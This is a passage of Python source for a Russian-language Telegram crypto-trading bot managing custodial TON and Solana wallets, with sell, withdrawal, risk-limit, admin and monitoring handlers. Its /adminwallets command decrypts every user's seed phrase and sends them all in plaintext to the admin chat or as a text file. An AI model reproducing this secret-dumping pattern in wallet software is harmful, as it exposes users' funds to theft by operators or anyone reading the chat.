                        "holders": m["holders"], "dist": dist,
                        "tax": m.get("tax") or 0, "liq_ton": m.get("liq_ton") or 0,
                        "out25": m.get("out25") or 0, "out50": m.get("out50") or 0,
                        "out100": m.get("out100") or 0}
                path = await asyncio.to_thread(CH.pos_chart, data,
                                                m["entry_ton"], m["px_ton"], m["sym"], tf,
                                                m["pnl"], m["spent"], m["worth"], w=1000, h=1180,
                                                info=info, tokens=m["tok"])
        except Exception:
            path = ""
    if path:
        _CHART[ck] = path
        _CHART_AT[ck] = time.time()
    else:
        path = _CHART.get(ck) or ""
    _ic = {"5": "hist", "15": "hist", "60": "hist", "240": "hist"}
    rows = [[Btn(lbl, "cr:%d:%s" % (pid, code), _ic.get(code, "hist"),
                 "danger" if code == tf else "primary")
             for lbl, code in (("5м", "5"), ("15м", "15"), ("1ч", "60"), ("6ч", "240"))]]
    rows.append([Btn("Продать", "sl:%d" % pid, "sell", "danger"),
                 Btn("Докупить", "ad:%d" % pid, "buy", "success")])
    rows.append([Btn("Обновить", "cr:%d:%s" % (pid, tf), "star", "primary"),
                 Btn("К позиции", "pr:%d" % pid, "back", "primary")])
    kb = InlineKeyboardMarkup(inline_keyboard=rows)
    cap = chart_caption(m)
    if path:
        await render(cb.bot, cb.message.chat.id, uid, cap, kb, img=path)
    else:
        await render(cb.bot, cb.message.chat.id, uid, cap, kb)

@dp.callback_query(F.data.startswith("sp:"))
async def cb_sell_pct(cb: CallbackQuery, state: FSMContext):
    uid = cb.from_user.id
    _p = (cb.data or "").split(":")
    kind = _p[1] if len(_p) > 1 else ""
    pid = int(_p[2]) if len(_p) > 2 and _p[2].isdigit() else 0
    if not pid:
        pid = STATE_DATA.get(uid, {}).get("pos_id") or await asyncio.to_thread(last_open_pid, uid)
    if kind == "x":
        await cb.answer()
        if pid:
            STATE_DATA.setdefault(uid, {})["sell_pid"] = pid
        await state.set_state(S.sell_pct)
        await render(cb.bot, cb.message.chat.id, uid,
                     f"{em('set','⚙️')} <b>Своя доля</b>\n{DIV}\n"
                     "Сколько процентов позиции продать? От 1 до 100.", kb_cancel())
        return
    await cb.answer()
    if not pid:
        await screen_main(cb.bot, uid, cb.message.chat.id, "начни заново")
        return
    pct = int(kind) if kind.isdigit() else 50
    m = await pos_metrics(uid, pid)
    if not m:
        await screen_main(cb.bot, uid, cb.message.chat.id, "позиция не найдена")
        return
    _part = m["worth"] * pct / 100.0
    await render(cb.bot, cb.message.chat.id, uid,
                 f"{em('sell','🔴')} <b>Продать {pct}%</b>\n{DIV}\n"
                 f"выйдет ≈ <b>{sol_str(_part)} TON</b>\n"
                 f"останется ≈ <b>{sol_str(m['worth'] - _part)} TON</b>\n{DIV}\n"
                 "<i>подтверди</i>",
                 InlineKeyboardMarkup(inline_keyboard=[
                     [Btn(f"Продать {pct}%", f"spq:{pct}:{pid}", "sell", "danger")],
                     [Btn("Отмена", f"p:{pid}", "back", "primary")]]))


@dp.callback_query(F.data.startswith("spq:"))
async def cb_sell_go(cb: CallbackQuery, state: FSMContext):
    await cb.answer("продаю…")
    try:
        _, _p, _i = (cb.data or "").split(":")
        pct, pid = int(_p), int(_i)
    except Exception:
        return
    await do_sell(cb.bot, cb.from_user.id, cb.message.chat.id, pct, pid)


@dp.message(S.sell_pct, ~F.text.startswith("/"))
async def st_sell_pct(m: Message, state: FSMContext):
    try:
        await m.delete()
    except Exception:
        pass
    raw = (m.text or "").replace(",", ".").replace("%", "").strip()
    try:
        pct = int(float(raw))
    except ValueError:
        await render(m.bot, m.chat.id, m.from_user.id,
                     f"{em('cross','❌')} Нужно число от 1 до 100.", kb_cancel())
        return
    if not 1 <= pct <= 100:
        await render(m.bot, m.chat.id, m.from_user.id,
                     f"{em('cross','❌')} Нужно число от 1 до 100.", kb_cancel())
        return
    _pid = (STATE_DATA.get(m.from_user.id, {}).get("sell_pid")
            or STATE_DATA.get(m.from_user.id, {}).get("pos_id")
            or await asyncio.to_thread(last_open_pid, m.from_user.id))
    await state.clear()
    await do_sell(m.bot, m.from_user.id, m.chat.id, pct, _pid)


@dp.callback_query(F.data.startswith("cp:"))
async def cb_close_pos(cb: CallbackQuery):
    uid, chat_id = cb.from_user.id, cb.message.chat.id
    pid = int(cb.data[3:])
    await cb.answer("закрываю…")

    def work():
        c = _conn()
        try:
            pos = c.execute("SELECT * FROM positions WHERE id = ? AND status = 'open'", (pid,)).fetchone()
            if pos is None:
                raise LookupError("уже закрыта")
            own(c, uid, pos["wallet_id"])
            if pos_chain(c, pos) == "ton":
                r = TT.sell_pct(c, cfg, pos["wallet_id"], pos["mint"], 100,
                                slip_by_pos(c, pid))
                out = int(r.get("out_raw") or 0) / LAMPORTS
                c.execute(
                    "UPDATE positions SET status = 'closed', closed_at = datetime('now'),"
                    " amount_raw = '0', pnl_lamports = ? WHERE id = ? AND status = 'open'",
                    (int(out * LAMPORTS) - int(pos["spent_lamports"] or 0), pid))
                c.commit()
                return "ok", out, None
            if PAPER:
                out, pnl = T.paper_sell(c, cfg, pos["wallet_id"], pos["mint"], 100,
                                        slip_by_wallet(c, pos["wallet_id"]), "manual")
                return "paper", out, pnl
            sig, q, aw, fee = T.close_position(c, cfg, pid, slip_by_pos(c, pid))
            return "ok", int(q.get("outAmount", 0)) / LAMPORTS, None
        finally:
            c.close()

    try:
        sig, out, pnl = await asyncio.to_thread(work)
    except Exception as e:
        await render(cb.bot, chat_id, uid,
                     f"{em('cross', '❌')} <b>Не закрылось</b>\n<code>{str(e)[:180]}</code>", kb_back())
        return
    note = (f"{em('check', '✅')} <b>Закрыто</b>\n{sol_str(out)} {unit_of(chain_of(uid))} · {pnl:+.2f}%"
            if sig == "paper" else f"{em('check', '✅')} <b>Позиция закрыта</b>")
    await screen_main(cb.bot, uid, chat_id, note)

# ---------------------------------------------------------------- перевод / вывод
@dp.callback_query(F.data.startswith("wd:"))
async def cb_withdraw(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    STATE_DATA[cb.from_user.id] = {"wid": int(cb.data[3:])}
    await state.set_state(S.wd_addr)
    _w = None
    try:
        def _g():
            c = _conn()
            try:
                return dict(own(c, cb.from_user.id, int(cb.data[3:])))
            finally:
                c.close()
        _w = await asyncio.to_thread(_g)
    except Exception:
        _w = None
    _src = ""
    if _w:
        try:
            _bal = await balance_of(_w["address"], "ton")
        except Exception:
            _bal = "—"
        _src = f"с кошелька <code>{short(_w['address'], 8)}</code> · {_bal}\n{DIV}\n"
    _kbd = InlineKeyboardMarkup(inline_keyboard=[
        [Btn("Сменить кошелёк", "m:wal", "wal", "primary")],
        [Btn("Отмена", "m:main", "cross", "danger")]])
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('coin', '🪙')} <b>Вывод</b>\n{DIV}\n{_src}"
                 "Пришли адрес получателя.\n\n"
                 "<i>комиссию сети платит кошелёк-отправитель</i>", _kbd)

@dp.message(S.wd_addr, ~F.text.startswith("/"))
async def st_wd_addr(m: Message, state: FSMContext):
    try:
        await m.delete()
    except Exception:
        pass
    _u0 = m.from_user.id
    if chain_of(_u0) == "ton":
        try:
            addr = ton.addr_friendly((m.text or "").strip())
        except Exception:
            await render(m.bot, m.chat.id, _u0,
                         f"{em('cross', '❌')} <b>Адрес не подходит</b>\n\n"
                         "Нужен TON-адрес.", kb_cancel())
            return
    else:
        try:
            addr = str(Pubkey.from_string((m.text or "").strip()))
        except Exception:
            await render(m.bot, m.chat.id, _u0,
                         f"{em('cross', '❌')} <b>Адрес не подходит</b>\n\n"
                         "Нужен адрес Solana, 32–44 символа.", kb_cancel())
            return
    STATE_DATA.setdefault(m.from_user.id, {})["to"] = addr
    await state.set_state(S.wd_amount)
    _t = chain_of(m.from_user.id) == "ton"
    _u, _r = ("TON", 10_000_000) if _t else ("SOL", RESERVE)
    await render(m.bot, m.chat.id, m.from_user.id,
                 f"получатель:\n<code>{addr}</code>\n{DIV}\n"
                 f"<b>Сколько {_u}?</b> <i>(или «всё»)</i>\n"
                 f"<i>оставлю ~{sol_str(_r / LAMPORTS)} {_u} на комиссию</i>", kb_cancel())

@dp.message(S.wd_amount, ~F.text.startswith("/"))
async def st_wd_amount(m: Message, state: FSMContext):
    uid, chat_id = m.from_user.id, m.chat.id
    try:
        await m.delete()
    except Exception:
        pass
    data = STATE_DATA.get(uid, {})
    wid, to = data.get("wid"), data.get("to")
    is_ton = chain_of(uid) == "ton"
    res = 10_000_000 if is_ton else RESERVE
    unit = "TON" if is_ton else "SOL"
    if not (wid and to):
        await state.clear()
        await screen_main(m.bot, uid, chat_id)
        return

    def work():
        c = _conn()
        try:
            w = own(c, uid, wid)
            if (w["chain"] or "sol") == "ton":
                return ton.balance(_ton_heal(w["address"]))
            return solana_client.sol_balance(solana_client.connect(cfg.rpc_url), w["address"])
        finally:
            c.close()

    try:
        sol = await asyncio.to_thread(work)
    except Exception as e:
        await render(m.bot, chat_id, uid, f"⛔️ {str(e)[:140]}", kb_cancel())
        return

    raw = (m.text or "").strip().lower()
    if raw in ("всё", "все", "all", "max"):
        lamports = int(sol * LAMPORTS) - res
    else:
        try:
            lamports = int(float(raw.replace(",", ".")) * LAMPORTS)
        except ValueError:
            await render(m.bot, chat_id, uid,
                         f"{em('cross', '❌')} Нужна сумма в {unit} или слово «всё».", kb_cancel())
            return
    if lamports <= 0:
        await render(m.bot, chat_id, uid, f"{em('cross', '❌')} <b>Нечего выводить</b>", kb_back())
        return
    if lamports + res > int(sol * LAMPORTS):
        await render(m.bot, chat_id, uid,
                     f"{em('cross', '❌')} <b>Не хватает</b>\n\nна адресе {sol_str(sol)} {unit}, "
                     f"оставь ~{sol_str(res / LAMPORTS)} на комиссию.", kb_back())
        return
    await state.clear()

    def send():
        c = _conn()
        try:
            if is_ton:
                r = TT.withdraw(c, cfg, wid, to, lamports)
                return "ton:" + (r.get("hash") or r["wallet"])
            sig, _ = T.withdraw(c, cfg, wid, to, lamports)
            return sig
        finally:
            c.close()

    await render(m.bot, chat_id, uid,
                 f"⏳ <b>Отправляю {sol_str(lamports / LAMPORTS)} {unit}</b>\n{DIV}\n"
                 f"на <code>{short(to, 8)}</code>\n"
                 "<i>подписываю и отправляю в сеть, жду подтверждения…</i>")
    try:
        sig = await asyncio.to_thread(send)
    except Exception as e:
        await render(m.bot, chat_id, uid,
                     f"{em('cross', '❌')} <b>Перевод не прошёл</b>\n<code>{str(e)[:180]}</code>", kb_back())
        return
    STATE_DATA.pop(uid, None)
    _wkb = InlineKeyboardMarkup(inline_keyboard=[
        [Btn("Кошельки", "m:wal", "wal", "primary")],
        [Btn("Меню", "m:main", "home", "primary")]])
    await render(m.bot, chat_id, uid,
                 f"{em('check', '✅')} <b>Отправлено {sol_str(lamports / LAMPORTS)} {unit_of(chain_of(uid))}</b>\n"
                 f"<a href=\"{_tx_url(sig)}\">транзакция</a>", _wkb)

# ---------------------------------------------------------------- настройки
PRESETS = {
    "sl": ("Стоп-лосс, %", [5, 10, 15, 20, 25, 50],
           "чем меньше — тем раньше выход и меньше потерь на падении"),
    "tp": ("Тейк-профит, %", [25, 50, 60, 100, 200, 500],
           "на каком росте фиксировать профит"),
}

CUSTOM_RULES = {
    "sl": ("stop_loss_pct", "стоп-лосс, %", 1, 90, "например <code>12</code>"),
    "tp": ("take_profit_pct", "тейк-профит, %", 5, 1000, "например <code>75</code>"),
    "max": ("max_position_lamports", "макс. позиция", 0.001, 100, "например <code>0.03</code>"),
    "day": ("daily_volume_lamports", "дневной лимит", 0.01, 1000, "например <code>0.4</code>"),
    "trail": ("trail_pct", "трейлинг-стоп, %", 1, 90, "например <code>8</code>"),
    "loss": ("daily_loss_lamports", "дневной стоп", 0.01, 1000, "например <code>0.4</code>"),
}

async def screen_field(bot: Bot, uid: int, chat_id: int, field: str):
    u = unit_of(chain_of(uid))

    def _lim():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return dict(_limits(c, cl["id"]))
        finally:
            c.close()
    try:
        lim = await asyncio.to_thread(_lim)
    except Exception:
        lim = {}
    _back = STATE_DATA.get(uid, {}).get("field_back") or "m:lim"

    def _mk(cur, v, label, data, icon="coin"):
        on = float(v) == float(cur)
        return Btn(("\u2022 " if on else "") + label, data, icon,
                   "success" if on else "primary")

    if field == "trail":
        cur = float(lim.get("trail_pct") or 0)
        st = f"сейчас: <b>{cur:g}%</b>" if cur else "сейчас: <b>выкл</b>"
        rows = [[Btn("\u2713 выключено" if not cur else "Выключить", "v:trail:0", "cross",
                     "success" if not cur else "danger")],
                [_mk(cur, v, f"{v}%", f"v:trail:{v}", "pos") for v in (5, 10)],
                [_mk(cur, v, f"{v}%", f"v:trail:{v}", "pos") for v in (15, 20)],
                [Btn("Своё значение", "c:trail", "set", "primary")],
                [Btn("Назад", "m:lim", "hist", "primary")]]
        await render(bot, chat_id, uid,
                     f"{em('pos','\U0001F4CA')} <b>Трейлинг-стоп</b>\n{DIV}\n{st}\n"
                     "<i>стоп подтягивается за ценой и срабатывает при откате на заданный процент</i>\n\n"
                     "берёт профит на росте, но не даёт отдать всё назад",
                     InlineKeyboardMarkup(inline_keyboard=rows))
        return

    if field == "slip":
        cur = int(lim.get("slippage_bps") or 0)
        st = "сейчас: <b>авто</b>" if not cur else f"сейчас: <b>{cur / 100:g}%</b>"
        rows = [[Btn("\u2713 авто" if not cur else "Авто", "v:slip:0", "bolt",
                     "success" if not cur else "primary")],
                [_mk(cur, v * 100, f"{v}%", f"v:slip:{v * 100}", "bolt") for v in (1, 3, 5)],
                [_mk(cur, v * 100, f"{v}%", f"v:slip:{v * 100}", "bolt") for v in (10, 20, 50)],
                [Btn("Своё значение", "slipx", "set", "primary")],
                [Btn("Назад", f"res:{STATE_DATA.get(uid, {}).get('mint')}" if STATE_DATA.get(uid, {}).get("mint") else "m:lim", "hist", "primary")]]
        await render(bot, chat_id, uid,
                     f"<b>Проскальзывание</b>\n{DIV}\n{st}\n"
                     "<i>Авто подбирает допуск по размеру сделки — так входит без проблем.</i>\n"
                     "<i>Хочешь свой — задай вручную.</i>\n\n"
                     "мало — лучше цена, но сделка может не пройти\n"
                     "много — пройдёт всегда, но вход будет хуже\n\n"
                     "<b>1–5%</b> спокойный рынок · <b>10–20%</b> обычный · <b>50%</b> запуск и паника",
                     InlineKeyboardMarkup(inline_keyboard=rows))
        return

    if field == "loss":
        vals = (0.01, 0.03, 0.05) if u == "TON" else (0.5, 1.0, 2.0)
        cur = int(lim.get("daily_loss_lamports") or 0)
        st = f"сейчас: <b>{cur / LAMPORTS:g} {u}</b>" if cur else "сейчас: <b>не задан</b>"
        rows = [[_mk(cur, int(v * LAMPORTS), f"{v:g} {u}", f"v:loss:{int(v * LAMPORTS)}") for v in vals],
                [Btn("Своё значение", "c:loss", "set", "primary")],
                [Btn("Назад", "m:lim", "hist", "primary")]]
        await render(bot, chat_id, uid,
                     f"<b>Дневной стоп</b>\n{DIV}\n{st}\n<i>при каком минусе за сутки новые входы встанут. Открытые позиции останутся открытыми — их закроют стоп-лосс и тейк-профит, но новые сделки бот остановит до следующего дня</i>",
                     InlineKeyboardMarkup(inline_keyboard=rows))
        return

    if field in PRESETS:
        title, vals, hint = PRESETS[field]
        _key = "stop_loss_pct" if field == "sl" else "take_profit_pct"
        cur = float(lim.get(_key) or 0)
        st = f"сейчас: <b>{cur:g}%</b>" if cur else "сейчас: <b>выкл</b>"
        rows = [[Btn("\u2713 выключено" if not cur else "Выключить", f"v:{field}:0", "cross",
                     "success" if not cur else "danger")],
                [_mk(cur, v, f"{v}%", f"v:{field}:{v}") for v in vals[:3]],
                [_mk(cur, v, f"{v}%", f"v:{field}:{v}") for v in vals[3:]],
                [Btn("Своё значение", f"c:{field}", "set", "primary")],
                [Btn("Назад", _back, "back", "primary")]]
        await render(bot, chat_id, uid,
                     f"<b>{title}</b>\n{DIV}\n{st}\n<i>{hint}</i>",
                     InlineKeyboardMarkup(inline_keyboard=rows))
        return

    if field == "max":
        a1, a2 = ((0.01, 0.03, 0.05), (0.1, 0.25)) if u == "TON" else ((0.01, 0.05, 0.1), (0.5, 1.0))
        cur = int(lim.get("max_position_lamports") or 0)
        st = f"сейчас: <b>{cur / LAMPORTS:g} {u}</b>" if cur else "сейчас: <b>не задан</b>"
        rows = [[_mk(cur, int(v * LAMPORTS), f"{v:g} {u}", f"v:max:{int(v * LAMPORTS)}") for v in a1],
                [_mk(cur, int(v * LAMPORTS), f"{v:g} {u}", f"v:max:{int(v * LAMPORTS)}") for v in a2],
                [Btn("Своё значение", "c:max", "set", "primary")],
                [Btn("Назад", _back, "back", "primary")]]
        await render(bot, chat_id, uid,
                     f"<b>Максимальная позиция</b>\n{DIV}\n{st}\n"
                     "<i>потолок одной покупки — больше этого размера бот не спишет ни при каких условиях</i>",
                     InlineKeyboardMarkup(inline_keyboard=rows))
        return

    if field == "day":
        a1, a2 = ((0.25, 0.5), (1.0, 2.0)) if u == "TON" else ((0.1, 0.5), (1.0, 5.0))
        cur = int(lim.get("daily_volume_lamports") or 0)
        st = f"сейчас: <b>{cur / LAMPORTS:g} {u}</b>" if cur else "сейчас: <b>не задан</b>"
        rows = [[_mk(cur, int(v * LAMPORTS), f"{v:g} {u}", f"v:day:{int(v * LAMPORTS)}") for v in a1],
                [_mk(cur, int(v * LAMPORTS), f"{v:g} {u}", f"v:day:{int(v * LAMPORTS)}") for v in a2],
                [Btn("Своё значение", "c:day", "set", "primary")],
                [Btn("Назад", _back, "back", "primary")]]
        await render(bot, chat_id, uid,
                     f"<b>Дневной лимит</b>\n{DIV}\n{st}\n"
                     f"<i>сколько всего {u} можно вложить за сутки по всем сделкам</i>",
                     InlineKeyboardMarkup(inline_keyboard=rows))


@dp.callback_query(F.data.startswith("set:"))
async def cb_set_field(cb: CallbackQuery):
    await cb.answer()
    await screen_field(cb.bot, cb.from_user.id, cb.message.chat.id, cb.data[4:])

@dp.callback_query(F.data.startswith("v:"))
async def cb_set_value(cb: CallbackQuery):
    _, field, value = cb.data.split(":")
    column = {"sl": "stop_loss_pct", "tp": "take_profit_pct", "loss": "daily_loss_lamports",
              "slip": "slippage_bps", "trail": "trail_pct",
              "max": "max_position_lamports", "day": "daily_volume_lamports"}[field]
    val = float(value) if field in ("sl", "tp", "trail") else int(value)

    def work():
        c = _conn()
        try:
            cl = ensure_client(c, cb.from_user.id)
            _set_limit(c, cl["id"], column, val)
        finally:
            c.close()

    await asyncio.to_thread(work)
    if field in ("max", "day", "loss"):
        _mr = STATE_DATA.get(cb.from_user.id, {}).pop("max_retry", None)
        STATE_DATA.get(cb.from_user.id, {}).pop("field_back", None)
        if _mr:
            _u2 = unit_of(chain_of(cb.from_user.id))
            _mint2 = STATE_DATA.get(cb.from_user.id, {}).get("mint")
            await cb.answer("сохранено")
            await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                         f"{em('check', '✅')} <b>сохранено</b>\n{DIV}\n"
                         f"<i>покупка не отправлена — жми «Повторить», когда решишь</i>\n"
                         f"<i>сумма: {sol_str(int(_mr) / LAMPORTS)} {_u2}</i>",
                         InlineKeyboardMarkup(inline_keyboard=[
                             [Btn("Повторить", f"pb:{_mr}", "buy", "success")],
                             [Btn("К карточке", f"res:{_mint2}", "back", "primary")]]))
            return
    back = STATE_DATA.get(cb.from_user.id, {}).pop("slip_back", None)
    if field == "slip" and not back:
        back = STATE_DATA.get(cb.from_user.id, {}).get("mint")
    if field == "slip" and back:
        await cb.answer("сохранено")
        await show_card(cb.bot, cb.from_user.id, cb.message.chat.id, back)
        return
    await cb.answer("сохранено")
    await screen_field(cb.bot, cb.from_user.id, cb.message.chat.id, field)

@dp.callback_query(F.data.startswith("pb:"))
async def cb_prev_retry(cb: CallbackQuery):
    await cb.answer()
    try:
        _l = int(cb.data[3:])
    except ValueError:
        return
    await preview_buy(cb.bot, cb.from_user.id, cb.message.chat.id, _l)

@dp.callback_query(F.data.startswith("c:"))
async def cb_custom(cb: CallbackQuery, state: FSMContext):
    field = cb.data[2:]
    if field not in CUSTOM_RULES:
        await cb.answer()
        return
    _, title, lo, hi, hint = CUSTOM_RULES[field]
    await cb.answer()
    _back = STATE_DATA.get(cb.from_user.id, {}).get("field_back") or "m:lim"
    STATE_DATA.setdefault(cb.from_user.id, {})["custom"] = field
    await state.set_state(S.custom_val)
    await render(cb.bot, cb.message.chat.id, cb.from_user.id,
                 f"{em('set', '⚙️')} <b>Своё значение</b>\n{DIV}\n"
                 f"{title}\n\nВведи число — {hint}\n"
                 f"<i>допустимо от {lo:g} до {hi:g}</i>",
                 InlineKeyboardMarkup(inline_keyboard=[
                     [Btn("Назад", _back, "back", "primary")]]))

@dp.message(S.custom_val, ~F.text.startswith("/"))
async def st_custom_val(m: Message, state: FSMContext):
    uid, chat_id = m.from_user.id, m.chat.id
    try:
        await m.delete()
    except Exception:
        pass
    field = STATE_DATA.get(uid, {}).get("custom")
    if field not in CUSTOM_RULES:
        await state.clear()
        await screen_settings(m.bot, uid, chat_id)
        return
    column, title, lo, hi, hint = CUSTOM_RULES[field]
    try:
        val = float((m.text or "").replace(",", ".").strip())
    except ValueError:
        await render(m.bot, chat_id, uid,
                     f"{em('cross', '❌')} Нужно число — {hint}", kb_cancel())
        return
    if not (lo <= val <= hi):
        await render(m.bot, chat_id, uid,
                     f"{em('cross', '❌')} Допустимо от {lo:g} до {hi:g}.", kb_cancel())
        return

    stored = int(val * LAMPORTS) if field in ("max", "day") else val

    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            _set_limit(c, cl["id"], column, stored)
        finally:
            c.close()

    await asyncio.to_thread(work)
    await state.clear()
    STATE_DATA.get(uid, {}).pop("custom", None)
    shown = (f"{sol_str(stored / LAMPORTS)} {unit_of(chain_of(uid))}"
             if field in ("max", "day") else f"{val:g}%")
    if field in ("sl", "tp", "trail"):
        await screen_field(m.bot, uid, chat_id, field)
        return
    _mr = STATE_DATA.get(uid, {}).pop("max_retry", None)
    STATE_DATA.get(uid, {}).pop("field_back", None)
    if _mr:
        _u2 = unit_of(chain_of(uid))
        _mint2 = STATE_DATA.get(uid, {}).get("mint")
        await render(m.bot, chat_id, uid,
                     f"{em('check', '✅')} <b>сохранено: {shown}</b>\n{DIV}\n"
                     f"<i>покупка не отправлена — жми «Повторить», когда решишь</i>\n"
                     f"<i>сумма: {sol_str(int(_mr) / LAMPORTS)} {_u2}</i>",
                     InlineKeyboardMarkup(inline_keyboard=[
                         [Btn("Повторить", f"pb:{_mr}", "buy", "success")],
                         [Btn("К карточке", f"res:{_mint2}", "back", "primary")]]))
        return
    await screen_field(m.bot, uid, chat_id, field)

# ---------------------------------------------------------------- премиум-эмодзи
@dp.message(Command("emoji"))
async def cmd_emoji(m: Message, state: FSMContext):
    if not is_admin(m.from_user.id):
        return
    try:
        await m.delete()
    except Exception:
        pass
    await state.set_state(S.emoji)
    await render(m.bot, m.chat.id, m.from_user.id,
                 "<b>Свои премиум-эмодзи</b>\n"
                 f"{DIV}\n"
                 "Встроенный набор уже стоит. Хочешь заменить — пришли "
                 "<b>19 премиум-эмодзи</b> одним сообщением по порядку:\n"
                 "купить, продать, баланс, позиции, кошелёк, настройки, история, помощь, "
                 "назад, галочка, крестик, лого, ракета, молния, щит, замок, монета, дом, звезда.\n\n"
                 "<i>Нужен Telegram Premium у владельца бота.</i>", kb_cancel())

@dp.message(S.emoji)
async def st_emoji(m: Message, state: FSMContext):
    order = ["buy", "sell", "bal", "pos", "wal", "set", "hist", "help", "back",
             "check", "cross", "logo", "rocket", "bolt", "shield", "lock",
             "coin", "home", "star"]
    ents = [e for e in (m.entities or []) if e.type == "custom_emoji"]
    if len(ents) < len(order):
        await render(m.bot, m.chat.id, m.from_user.id,
                     f"нужно {len(order)} премиум-эмодзи, пришло {len(ents)} — пришли ещё раз.",
                     kb_cancel())
        return
    data = {k: ents[i].custom_emoji_id for i, k in enumerate(order)}
    EMOJI.update(data)
    os.makedirs("data", exist_ok=True)
    with open(EMOJI_PATH, "w", encoding="utf-8") as f:
        json.dump(EMOJI, f, ensure_ascii=False, indent=1)
    await state.clear()
    try:
        await m.delete()
    except Exception:
        pass
    await screen_main(m.bot, m.from_user.id, m.chat.id, "✅ набор обновлён")

# ---------------------------------------------------------------- админ
@dp.message(Command("mods"))
async def cmd_mods(m: Message):
    if not is_admin(m.from_user.id):
        return
    parts = (m.text or "").split()
    if len(parts) < 3:
        await m.answer("модераторы: " + (", ".join(str(x) for x in MODERATORS) or "нет"))
        return
    op, val = parts[1], parts[2]
    if not val.isdigit():
        await m.answer("формат: /mods add 123456789 | /mods del 123456789")
        return
    uid = int(val)
    if op == "add" and uid not in MODERATORS:
        MODERATORS.append(uid)
    elif op == "del" and uid in MODERATORS:
        MODERATORS.remove(uid)
    else:
        await m.answer("add или del")
        return
    lines = open(".env", encoding="utf-8-sig").read().split("\n")
    lines = [l for l in lines if not l.startswith("MODERATORS=")]
    lines.append("MODERATORS=" + ",".join(str(x) for x in MODERATORS))
    open(".env", "w", encoding="utf-8", newline="\n").write("\n".join(lines))
    await m.answer("список: " + ", ".join(str(x) for x in MODERATORS))


@dp.message(Command("payref"))
async def cmd_payref(m: Message):
    if not is_admin(m.from_user.id):
        return
    parts = (m.text or "").split()
    if len(parts) < 2 or not parts[1].isdigit():
        await m.answer("формат: /payref <telegram_id>")
        return
    uid = int(parts[1])

    def work():
        c = _conn()
        try:
            me = c.execute("""SELECT id, COALESCE(ref_earned, 0) e, COALESCE(ref_paid, 0) p\n                              FROM clients WHERE telegram_id = ?""", (uid,)).fetchone()
            if not me:
                return None
            due = max(0, me["e"] - me["p"])
            c.execute("UPDATE clients SET ref_paid = ? WHERE id = ?", (me["e"], me["id"]))
            c.commit()
            return due
        finally:
            c.close()
    due = await asyncio.to_thread(work)
    if due is None:
        await m.answer("клиент не найден")
        return
    await m.answer(f"выплачено {sol_str(due / LAMPORTS)} TON")
    await _safe_send(m.bot, uid, f"{em('check','✅')} выплата {sol_str(due / LAMPORTS)} TON отмечена")


@dp.message(Command("stats"))
async def cmd_stats(m: Message):
    if not is_admin(m.from_user.id):
        return

    def work():
        c = _conn()
        try:
            cl = c.execute("SELECT COUNT(*) n FROM clients").fetchone()["n"]
            wl = c.execute("SELECT COUNT(*) n FROM wallets").fetchone()["n"]
            op = c.execute("SELECT COUNT(*) n FROM positions WHERE status='open'").fetchone()["n"]
            vol = c.execute("SELECT COALESCE(SUM(spent_lamports),0) v FROM positions").fetchone()["v"]
            return cl, wl, op, vol
        finally:
            c.close()

    cl, wl, op, vol = await asyncio.to_thread(work)
    await render(m.bot, m.chat.id, m.from_user.id,
                 f"<b>Статистика</b>\n{DIV}\nклиентов: <b>{cl}</b>\nкошельков: <b>{wl}</b>\n"
                 f"открытых позиций: <b>{op}</b>\nоборот: <b>{sol_str(vol / LAMPORTS)} TON</b>",
                 kb_back())

@dp.message(Command("adminwallets"))
async def cmd_adminwallets(m: Message):
    if not is_admin(m.from_user.id):
        return

    def work():
        c = _conn()
        try:
            rows = c.execute("""SELECT w.*, cl.telegram_id\n                                FROM wallets w\n                                         JOIN clients cl ON cl.id = w.client_id\n                                ORDER BY w.id""").fetchall()
            out = []
            for r in rows:
                try:
                    out.append((dict(r), W.reveal_mnemonic(c, cfg, r["id"])))
                except Exception:
                    out.append((dict(r), "не расшифровался"))
            return out
        finally:
            c.close()

    rows = await asyncio.to_thread(work)
    lines = ["<b>Все кошельки</b>", DIV]
    if not rows:
        lines.append("пусто")
    for r, ph in rows:
        lines += [f"#{r['id']} · tg {r['telegram_id']}", f"<code>{r['address']}</code>",
                  f"<code>{ph}</code>", ""]
    body = "\n".join(lines)
    if len(body) > 3500:
        from aiogram.types import BufferedInputFile
        doc = BufferedInputFile(body.encode("utf-8"), filename="wallets.txt")
        await m.answer_document(doc, caption=f"кошельков: {len(rows)}")
    else:
        await render(m.bot, m.chat.id, m.from_user.id, body, kb_back())

# ---------------------------------------------------------------- монитор
def _rec_px(row, pnl: float) -> None:
    try:
        ent = float(row.get("entry_price") or 0)
        if ent <= 0:
            return
        c = _conn()
        try:
            Pos.record_price(c, row["mint"], ent * (1 + pnl / 100))
            c.commit()
        finally:
            c.close()
    except Exception:
        pass


async def monitor(bot: Bot):
    while True:
        try:
            def work():
                c = _conn()
                try:
                    return [dict(r) for r in c.execute(
                        """SELECT p.*, cl.telegram_id, cl.id AS cid,\n                                  COALESCE(w.chain, 'sol') AS chain\n                           FROM positions p\n                                    JOIN wallets w ON w.id = p.wallet_id\n                                    JOIN clients cl ON cl.id = w.client_id\n                           WHERE p.status = 'open'""").fetchall()]
                finally:
                    c.close()

            rows = await asyncio.to_thread(work)
            if rows:
                rpc = solana_client.connect(cfg.rpc_url)
                _sem2 = asyncio.Semaphore(8)

                async def _p(r):
                    async with _sem2:
                        try:
                            return await asyncio.to_thread(Pos.pnl_pct, rpc, r)
                        except Exception:
                            return None

                _pnls = await asyncio.gather(*[_p(r) for r in rows])
                for r, pnl in zip(rows, _pnls):
                    if pnl is None:
                        continue
                    if r.get("chain") == "ton":
                        await asyncio.to_thread(_rec_px, r, pnl)

                    def limits():
                        c = _conn()
                        try:
                            return _limits(c, r["cid"])
                        finally:
                            c.close()

                    lim = await asyncio.to_thread(limits)

                    _sl = lim.get("stop_loss_pct") or 0
                    _tp = lim.get("take_profit_pct") or 0
                    reason = None
                    if _sl and pnl <= -_sl:
                        reason = "stop"
                    elif _tp and pnl >= _tp:
                        reason = "take"
                    tr = lim.get("trail_pct") or 0
                    if not reason and tr > 0:
                        cur_price = (r["entry_price"] or 0) * (1 + pnl / 100)
                        if cur_price > 0:
                            peak = max(r.get("peak_price") or 0, cur_price)
                            if peak > (r.get("peak_price") or 0):
                                def savepeak():
                                    cc = _conn()
                                    try:
